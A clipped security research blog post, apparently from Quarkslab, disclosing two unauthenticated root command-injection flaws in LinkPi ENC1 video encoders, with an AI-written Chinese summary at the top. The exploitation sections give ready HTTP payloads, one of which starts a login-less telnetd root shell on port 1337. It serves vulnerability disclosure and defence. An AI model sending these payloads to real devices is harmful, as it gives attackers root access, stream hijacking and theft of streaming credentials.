---
title: "LinkPi ENC1: You're live... as root"
source: http://blog.quarkslab.com/linkpi-enc1-youre-live-as-root.html
source_host: blog.quarkslab.com
clip_date: 2026-12-18T02:45:34+08:00
trace_id: 69566559-b6ef-4c39-b510-bcdd64e7df25
content_hash: 2bc09ab7f282381225f59f3b29116bf2c7a81e80211c129dc7e70b45c73f7b63
status: synced
tags:
  - 漏洞分析
  - 硬件逆向
series: null
feed_source: Quarkslab
ai_summary: "**TL;DR：** LinkPi ENC1/ENC1v2/ENC1v3 视频编码器的 Web 界面中有两个未授权接口，攻击者只需发送一次 HTTP 请求即可获得 `root` 权限的 Shell。"
ai_summary_style: key-points:weak
images_status:
  total: 10
  succeeded: 10
  failed_urls: []
notion_page_id: 43975244-d011-8149-a014-fc93fe0d9787
ioc:
  cves: []
  cwes: []
  hashes:
    - c780e735676a9e0c1e34fc9413516c4f
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points:weak）**
>
> **TL;DR：** LinkPi ENC1/ENC1v2/ENC1v3 视频编码器的 Web 界面中有两个未授权接口，攻击者只需发送一次 HTTP 请求即可获得 `root` 权限的 Shell。
> 
> - **研究背景：** 这类编码器通常会被接入网络，配置后长期保持在线而无人监控；整个 Web 服务（包括 nginx 和 PHP-FPM）都以 `root` 运行，并且 PHP-FPM 启动了 `-R` 参数，因此任何 PHP 侧的注入都会直接变成以 `root` 权限执行代码。
> - **固件获取：** 官方 Gitee/Yuque 上公开了从 `20200823` 到 `20260930` 的全套固件（含 v2/v3）；`rootfs.img` 是 UBI 镜像，可用 `ubi_reader` 解包，v3 的 `rootfs.ext4` 是 Android sparse 镜像，可用 `simg2img` 转换后挂载。
> - **认证缺口：** `/link/webflex` 下的页面都通过 `link/session.php` 校验会话；排除这些使用校验会话的页面后，就得到未认证的攻击面，其中 `/link/relay.php` 与 `/link/upgrade.php` 最突出。
> - **漏洞一 relay.php：** 该接口把 JSON 中的 `url` 拆解为 `Link\Ctx\` 下的类名和方法名，再通过反射直接调用，没有鉴权，也没有白名单；`Root::delResFile` 会执行 `exec('rm /link/res/' . $param)`，在 `data` 中加入一个 `;` 就能执行任意命令（`../` 还能删除任意文件）；由于 nginx 在无认证的情况下提供 `/config/` 路径，可将命令输出重定向到 /link/config/rce.txt 再读取，或启动 `/usr/sbin/telnetd -l /bin/sh -p 1337` 获得交互式 root shell。影响 ENC1 builds `20231130`–`20260930` 以及 v2/v3 的 `20240531`。
> - **漏洞二 upgrade.php：** `action=update` 时，代码把用户可控的 `chip`、`type`、`name` 拼入 URL，再通过 `exec("wget -O ... $remote ...")` 执行命令，未做任何转义；下载使用明文 HTTP，可被中间人攻击。该文件自 `20231130` 起存在，但到 `20260731` 才因把同步 `copy()` 改成后台 `wget` 而变得可注入。
> - **风险后果：** 攻击者可窃听或录制流、替换画面内容，窃取已配置的 RTMP key 或 SRT passphrase，或把设备当作内网跳板；建议将这类设备隔离到独立网络。

Compact video encoders are everywhere. Churches, classrooms, conference rooms, live events and so on. They sit on the network, take a signal and push it to RTMP, SRT, NDI or HLS servers, and nobody really thinks about them once the stream is up. This article shows how two unauthenticated endpoints in the web interface of LinkPi ENC1 encoders (and their ENC1v2/ENC1v3 variants) gave `root` shells with a single HTTP request.

* * *

## Introduction

This is the seventeenth article I have written at Quarkslab, and this time I went back to embedded devices. After [OLTs](https://blog.quarkslab.com/how-olts-may-have-exposed-entire-isp-networks.html), I got lucky to look at something smaller, cheaper, and much more common. A hardware video encoder.

During Red Team engagements, we regularly stumble upon devices that nobody remembers installing. Video encoders are a good example. They are plugged in once, configured through a Web interface, and then left on the network for years. If one of them can be compromised without credentials, it becomes a perfect foothold. A Linux box, running as `root`, rarely monitored, and usually trusted by the rest of the network.

> 😈 Why did we look at LinkPi?
> 
> The research described in this blog post was conducted on a firmware and device faced during a Red Team engagement. These devices pose serious risk and should not be connected to your network. If you must used them, our recommendation is to place them on an isolated network.

## What is a LinkPi ENC1?

LinkPi is a manufacturer of compact audio/video encoders and decoders. The ENC1 is their entry-level encoder. It captures an audio/video signal, encodes it and pushes it to one or more streaming destinations.

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/233e8a20298facd3.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/c0.png)

## Retrieval of the firmware

The first step in vulnerability research is getting the firmware of the targeted device. Fortunately, LinkPi makes this step very easy. Firmware images are publicly available on [Gitee wiki](https://gitee.com/LinkPi/Encoder/wikis/%E5%8D%87%E7%BA%A7&%E5%88%B7%E6%9C%BA/%E5%88%B7%E6%9C%BA%E5%8C%85) and on their [Yuque documentation](https://www.yuque.com/linkpi/encoder/kpvg3mbg5ussrx69).

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2e007cf866f01c2c.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/c1.png)

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c9384cb8ed6a02a5.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/c2.png)

I collected firmware images, from build `20200823` to build `20260930`, including the `ENC1v2` and `ENC1v3` hardware revisions. Having the full history is extremely useful. It allows us to know exactly when a vulnerability was introduced, and to check whether it was ever fixed.

Each archive contains the same set of files.

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/50c6ad35e26e04ba.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/c3.png)

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7f9c44b9e4dc3213.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/c4.png)

> 💡 Extracting the root filesystem:
> 
> The `rootfs.img` file is a UBI image and can be extracted with [ubi_reader](https://github.com/onekey-sec/ubi_reader) (`ubireader_extract_files rootfs.img`). The `ENC1v3` revision ships an Android sparse image (`rootfs.ext4`) instead, which can be converted with `simg2img` and mounted as a regular ext4 filesystem.

## Analysis of the firmware

### Who runs the Web server?

The boot sequence starts in /etc/init.d/rcS, which ends up calling /link/shell/init.sh, which itself calls /link/shell/init/service.sh. This last script starts the services listed in /link/config/service.json.

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/af35dab10713bcc6.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/c5.png)

File: /link/shell/init/service.sh

```bash
...

if [ "$fac" == "REC1" ] || [ "$fac" == "ENCD1" ]; then
  ifconfig eth1:0 192.168.88.88 netmask 255.255.255.0 up
else
  ifconfig eth0:0 192.168.88.88 netmask 255.255.255.0 up
fi

...

if [ $(jget telnet) == "true" ]; then
  /usr/sbin/telnetd
fi

...

if [ $(jget php) == "true" ]; then
  /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini
fi

if [ $(jget nginx) == "true" ]; then

  ...

  /usr/nginx/sbin/nginx -p /usr/nginx
fi

...
```

Two things caught my attention here. First, every device configures a secondary, hardcoded IP address (`192.168.88.88`) on its main interface, regardless of the network configuration chosen by the user. Second, PHP-FPM is started with the `-R` flag (`--allow-to-run-as-root`).

Let's look at its configuration.

File: /usr/php/etc/php-fpm.conf

```
[www]
user = root
listen = 127.0.0.1:9000

...
```

File: /usr/nginx/conf/nginx.conf

```
user root root;

...
```

> 💡 Everything runs as root:
> 
> Both `nginx` and the PHP-FPM workers run as `root`. In other words, any command injection in any PHP file of the Web interface directly results in code execution as `root`.

### How is authentication enforced?

The Web interface is served from /link/webflex. The pages (dashboard.php, encode.php, sys.php, etc.) all include the file link/session.php at the top.

File: /link/webflex/link/session.php

```php
<?php
session_start();
$request = $_SERVER['REQUEST_URI'];
if(!in_array($_SESSION['login'], ["admin", "superadmin"]))
{
    if(!in_array($request, ["/login.php", "/login.php?u=e"])) {
        header("Location:/login.php");
        exit();
    }
}

...

?>
```

Listing the files that do not include it is therefore a good way to find the unauthenticated attack surface.

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2558d9bdd7f1aeb0.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/c6.png)

The list is longer than expected, but two files stand out /link/relay.php and /link/upgrade.php. The others are left as an exercise for the reader.

## Unauthenticated Command Execution as root via /link/relay.php

| Tested firmware |
| --- |
| ENC1 builds `20231130` to `20260930` (latest at the time of writing) |
| ENC1v2 build `20240531` (only version tested for this hardware version) |
| ENC1v3 build `20240531` (only version tested for this hardware version) |

### Reflection

The Web frontend does not talk to dozens of PHP endpoints. It talks to /link/relay.php.

File: /link/webflex/assets/js/lp.utils.js

```
...

        axios.post('/link/relay.php', {url:url,data:data})
            .then(response => {
                resolve(response.data);
            })

...
```

The server side is short enough to be shown in full.

File: /link/webflex/link/relay.php

```php
<?php

namespace Link;
use Exception;
use ReflectionClass;
use ReflectionException;

require __DIR__ . '/autoload.php';

$param = file_get_contents("php://input");
if(is_null(json_decode($param)))
    $param = json_encode($_POST);
$param = json_decode($param,true);

try
{
    $query = explode("/", $param['url']);
    $class_name="";$func_name="";
    for($i=0;$i<count($query);$i++)
    {
        if(empty($query[$i]))
            continue;

        if($i != count($query)-1)
        {
            if(empty($class_name))
                $class_name = ucfirst($query[$i]);
            else
                $class_name=$class_name.'\\'.ucfirst($query[$i]);
        }
        else
        {
            $func_name = $query[$i];
        }
    }
    $class_name ="Link\\Ctx\\".$class_name;
    $class = new ReflectionClass($class_name);
    $func = $class->getMethod($func_name);
    $result = $func->invokeArgs($class->newInstance(), [$param['data']]);
    echo $result;
}
catch(ReflectionException $rex)
{
    echo Basic::handleRet('','error','没有找到对应接口','no corresponding interface was found');
}
catch (Exception $ex)
{
    echo Basic::handleRet('','error',$ex->getMessage(),$ex->getMessage());
}
```

The logic is the following.

1.  The JSON `url` parameter is split on `/`. All segments except the last one form a class name under the `Link\Ctx\` namespace, the last segment is the method name.
2.  The class is instantiated through `ReflectionClass`, and the method is called with the JSON `data` parameter as its only argument.
3.  There is no `session_start()`, no include of session.php, and no allowlist of methods.

In other words, `{"url":"root/delResFile","data":"foo"}` executes `(new Link\Ctx\Root())->delResFile("foo")`, and anyone who can reach the Web interface can call any method of any class under /link/webflex/link/ctx/.

### Finding a sink

The ctx/ directory contains five classes exposing around a hundred methods, with calls to `exec()` and similar functions. The very first method of class `Root` is enough.

File: /link/webflex/link/ctx/root.php Class: `Root` Function: `delResFile()`

```php
<?php
...
class Root extends Basic
{
    public function delResFile($param)
    {
        exec( 'rm /link/res/' . $param );
        return $this->handleRet('','success','删除成功','Delete file successful');
    }
...
```

The argument is concatenated into a shell command without any sanitization. A `;` in `data` is all it takes to inject a command (and, as a bonus, `../` gives an arbitrary file deletion).

### Exploitation

Since the injection is blind, we need a way to read the output back. Looking at the `nginx` configuration, the directory /link/config/ is served without authentication on the route /config/.

File: /usr/nginx/conf/web.conf

```
    location /config/ {
        alias /link/config/;
        add_header Cache-Control no-store;
        add_header Access-Control-Allow-Origin *;
        ...
    }
```

We can therefore redirect the output of our command to a file in /link/config/ and fetch it.

Request:

```bash
POST /link/relay.php HTTP/1.1
Host: 192.168.64.2
Content-Type: application/json

{"url":"root/delResFile","data":"x;id>/link/config/rce.txt;"}
```

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7cecba102c3e2b38.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/ca.png)

Command:

```
curl http://192.168.64.2/config/rce.txt
```

Output:

```
uid=0(root) gid=0(root)
```

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/91141586f7df8004.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/cb.png)

### Getting an interactive root shell

BusyBox `telnetd` is available on the device. Starting it on another port with `/bin/sh` as login program gives a login-less `root` shell.

Request:

```bash
POST /link/relay.php HTTP/1.1
Host: 192.168.64.2
Content-Type: application/json

{"url":"root/delResFile","data":"x;/usr/sbin/telnetd -l /bin/sh -p 1337;"}
```

[![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f9bf5e2969681d31.png)](http://blog.quarkslab.com/resources/2026-12-17_linkpi-rce/cc.png)

Command:

```
telnet 192.168.64.2 1337
```

## Unauthenticated Command Execution as root via /link/upgrade.php

| Tested firmware |
| --- |
| ENC1 builds `20260731` and `20260930` (latest at the time of writing) |

The second endpoint is used by the online upgrade feature. It is not routed through relay.php, and it does not include session.php either.

File: /link/webflex/link/upgrade.php (md5: `c780e735676a9e0c1e34fc9413516c4f`)

```php
<?php
set_time_limit (600);

$param = file_get_contents("php://input");
if(is_null(json_decode($param)))
    $param = json_encode($_POST);
$param = json_decode(urldecode($param),true);

$dpath = '/link/update/update.tar';
$name = $param["name"];
$chip = $param["chip"];
$type = $param["type"];
$remote= sprintf("http://help.linkpi.cn:5735/upgrade/%s/%s/%s", $chip, $type, $name);
$action = $param["action"];
if($action == "update")
{
    $header_array = get_headers($remote, true);
    $file_size = $header_array['Content-Length'];
    echo json_encode(["size"=>$file_size]);
    fastcgi_finish_request();
    exec("wget -O $dpath $remote > /dev/null 2>&1 &");
}

...
```

The `update` action builds a download URL from three user-controlled parameters (`chip`, `type` and `name`) and hands it to `wget` through `exec()`. Once again, nothing is escaped. Note also that TLS is NOT used, anyone can Man-in-the-Middle the HTTP request.

### When a refactoring introduces a vulnerability

This is where having 27 firmware images pays off. The file upgrade.php has existed since build `20231130`, but it was not vulnerable until build `20260731`. Here is the diff between builds `20260531` and `20260731`.

The PHP `copy()` call, which downloaded the update synchronously inside the request, was replaced with a backgrounded `wget`, probably to avoid blocking the PHP worker during large downloads. A reasonable performance fix that turned an unauthenticated endpoint into an unauthenticated `root` shell.

### Exploitation

The injected command is placed in `name`.

```swift
wget -O /link/update/update.tar http://help.linkpi.cn:5735/upgrade/x/x/x ; id > /link/config/rce.txt;# > /dev/null 2>&1 &
```

Request:

```bash
POST /link/upgrade.php HTTP/1.1
Host: 192.168.64.2
Content-Type: application/json

{"action":"update","chip":"x","type":"x","name":"x ; id > /link/config/rce.txt;#"}
```

Command:

```
curl http://192.168.64.2/config/rce.txt
```

Output:

```
uid=0(root) gid=0(root)
```

## Tested versions

| Firmware | Build | relay.php | upgrade.php |
| --- | --- | --- | --- |
| ENC1 | `20200823` to `20231031` | Not present | Not present |
| ENC1 | `20231130`, `20231229` | Vulnerable | Not vulnerable (`copy()`) |
| ENC1 | `20240131` to `20260531` | Vulnerable | Not vulnerable (`copy()`) |
| ENC1v2 / ENC1v3 | `20240531` | Vulnerable | Not vulnerable (`copy()`) |
| ENC1 | `20260731`, `20260930` | Vulnerable | Vulnerable |

## Conclusion

Two unauthenticated endpoints, one HTTP request each, and the result is the same. A `root` shell on a device that sits on a production network and receives (or emits) live audio and video.

An attacker with this level of access can watch or record the streams going through the encoder, replace them with their own content, steal the credentials of the streaming platforms configured on the device (RTMP keys, SRT passphrases), or simply use the encoder as a quiet pivot inside the network (which we did).

## Going further

I focused on the two most trivial vulnerabilities, but the attack surface is much larger than that, who knows what else is in there? Answer: A lot:)
